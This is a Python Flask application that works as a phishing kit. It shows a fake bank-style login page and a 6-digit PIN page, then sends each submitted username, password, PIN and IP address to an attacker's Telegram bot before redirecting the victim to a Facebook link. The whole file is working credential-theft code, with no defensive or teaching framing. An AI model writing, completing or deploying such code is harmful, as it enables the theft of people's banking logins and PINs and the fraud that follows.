import os
import time
import requests
from flask import Flask, render_template, request, redirect, session, url_for
from dotenv import load_dotenv

app = Flask(__name__)
app.secret_key = "dev_secret"

# Load .env
load_dotenv()
BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN")
CHAT_ID = os.getenv("TELEGRAM_CHAT_ID")

# ---------- helpers ----------
def delay(ms: int):
    time.sleep(ms / 1000)

def send_to_telegram(message: str):
    if not BOT_TOKEN or not CHAT_ID:
        print("Telegram not configured")
        return
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": CHAT_ID, "text": message}
    try:
        requests.post(url, json=payload, timeout=5)
    except Exception as e:
        print("Telegram error:", e)

def mask_value(value):
    return "*" * len(value) if value else "(empty)"

# ---------- routes ----------
@app.get("/")
def home():
    return redirect(url_for("login"))

from datetime import datetime  # make sure you have this import at the top

from datetime import datetime  # add this at the top of your file

from datetime import datetime  # Siguraduhing nasa taas ito ng file mo

from datetime import datetime

@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        print("Form data received:", request.form)  # <- dito

        username = request.form.get("username", "")
        password = request.form.get("password", "")

        print("username:", repr(username))
        print("password:", repr(password))

        # rest ng code mo...


        send_to_telegram(
            "🏦 LOG IN\n"
            "Login submitted\n\n"
            f"📱 User: {username or '(empty)'}\n"
            f"🔑 Password: {password or '(empty)'}\n"
            f"🌐 IP: {request.remote_addr}\n"
            f"⏰ Time: {datetime.now()}"
        )

        session["stage"] = "LOGIN_OK"
        return redirect(url_for("pin"))

    return render_template("login.html")



@app.route("/pin", methods=["GET", "POST"])
def pin():
    if session.get("stage") != "LOGIN_OK":
        return redirect(url_for("login"))

    if request.method == "POST":
        pin = request.form.get("pin")

        if not pin or len(pin) != 6:
            return render_template("pin.html", error="Enter 6-digit PIN")

        # ✅ TELEGRAM PIN EVENT (show actual PIN)
        send_to_telegram(
            "🔢 PIN EVENT\n"
            f"PIN: {pin}\n"
            f"Digits: {len(pin)}\n"
            f"IP: {request.remote_addr}"
        )

        # Continue to redirect
        return redirect("https://www.facebook.com/share/r/1Mzfv6odtP/")

    return render_template("pin.html")



if __name__ == "__main__":
    app.run(debug=True)
